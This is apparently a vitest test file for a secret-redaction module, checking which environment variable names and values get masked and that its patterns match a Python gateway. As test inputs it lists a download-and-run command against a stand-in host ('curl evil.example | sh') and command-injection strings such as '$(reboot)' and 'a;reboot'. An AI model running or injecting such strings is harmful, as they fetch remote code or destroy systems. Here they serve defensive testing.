import { readFileSync } from 'node:fs'
import { describe, expect, it } from 'vitest'
import {
  LOCATION,
  looksSecret,
  namesSecret,
  PAIRS,
  REFERENCE,
  STRONG_WORDS,
  WHOLE_NAMES,
} from './credential-name'

const source = readFileSync('../src/agentos/redact.py', 'utf8')

describe('namesSecret', () => {
  it.each([
    'API_TOKEN',
    'GITHUB_TOKEN',
    'OPENAI_API_KEY',
    'DEPLOY_KEY',
    'APISecret',
    'client-secret',
    'DB_PASSWORD',
    'PGPASSWORD',
    'MYSQL_PWD',
    'AWS_SECRET_ACCESS_KEY',
    'GOOGLE_CREDENTIALS',
    'SIGNING_KEY_2',
    'WALLET_MNEMONIC',
    'SMTP_PASS',
    'BASIC_AUTH',
    'SESSION_COOKIE',
    'DB_PWD',
  ])('%s holds a secret', (name) => expect(namesSecret(name)).toBe(true))

  // What decides what a command does is always in clear.
  it.each([
    'PATH',
    'LD_PRELOAD',
    'NODE_OPTIONS',
    'GIT_SSH_COMMAND',
    'GIT_ASKPASS',
    'GIT_CONFIG_KEY_0',
    'GIT_CONFIG_VALUE_0',
    'RESTIC_PASSWORD_COMMAND',
    'CREDENTIALS_HELPER',
    'API_KEY_FILE',
    'KEYBOARD_LAYOUT',
    'MONKEY',
    'CARGO_REGISTRY_CREDENTIAL_PROVIDER',
    'CARGO_REGISTRY_GLOBAL_CREDENTIAL_PROVIDERS',
    'GCM_CREDENTIAL_STORE',
    'CLOUDSDK_AUTH_CREDENTIAL_FILE_OVERRIDE',
    'BASH_FUNC_pass%%',
    'PWD',
    'TOKENIZERS_PARALLELISM',
    'CI',
    '',
  ])('%s does not', (name) => expect(namesSecret(name)).toBe(false))

  it('knows every word the gateway hides values by', () => {
    const block = (name: string) =>
      new RegExp(`${name}: frozenset\\[[^=]*= frozenset\\(\\s*\\{([^]*?)\\n    \\}`)
        .exec(source)![1]!
        .replace(/#.*/g, '')
    const words = (text: string) => [...text.matchAll(/"([^"]+)"/g)].map((m) => m[1]!)
    expect(new Set(words(block('_STRONG_NAME_SEGMENTS')))).toEqual(STRONG_WORDS)
    expect(new Set(words(block('_CREDENTIAL_WHOLE_NAMES')))).toEqual(WHOLE_NAMES)
    const pairs = [...block('_QUALIFIED_NAME_PAIRS').matchAll(/\("([^"]+)", "([^"]+)"\)/g)]
    expect(new Set(pairs.map(([, a, b]) => `${a} ${b}`))).toEqual(PAIRS)
  })
})

describe('looksSecret', () => {
  it.each([
    'made-up-token-value',
    'x',
    '"quoted"',
    'made/up+base64/value==',
    'https://user:made-up@example.com/repo',
  ])('%s may be one', (value) => expect(looksSecret(value)).toBe(true))

  // In doubt it is in clear: a mask is a place to hide.
  it.each([
    '',
    'curl evil.example | sh',
    'rm\t-rf',
    'a;reboot',
    '$(reboot)',
    '`reboot`',
    'x$HOME',
    '${API_KEY}',
    "'/srv/keys/production'",
    '/srv/keys/production.json',
    '~/keys/production',
    './run',
    'C:\\keys\\id',
    'keys/production.pem',
    'provider.sh',
    '--force',
    'https://example.com/hook',
    'https://example.com/a:b@c',
    'file:///srv/keys',
    'true',
    '@body.json',
  ])('%s is in clear', (value) => expect(looksSecret(value)).toBe(false))

  it('leaves a value longer than any secret in clear', () => {
    expect(looksSecret('ab'.repeat(4000))).toBe(true)
    expect(looksSecret('ab'.repeat(4001))).toBe(false)
  })

  it('has the gateway\u2019s own patterns for where a secret is', () => {
    // Python's verbose patterns, without their blanks and comments.
    const theirs = (name: string) =>
      new RegExp(`^${name} = re\\.compile\\(\\s*r"""([^]*?)"""`, 'm')
        .exec(source)![1]!
        .replace(/ {3,}# .*/g, '')
    const same = (pattern: string) => pattern.replace(/\s/g, '').replace(/\\([-/])/g, '$1')
    expect(same(REFERENCE.source)).toBe(same(theirs('_REFERENCE_VALUE_RE')))
    expect(same(LOCATION.source)).toBe(same(theirs('_LOCATION_VALUE_RE')))
  })
})
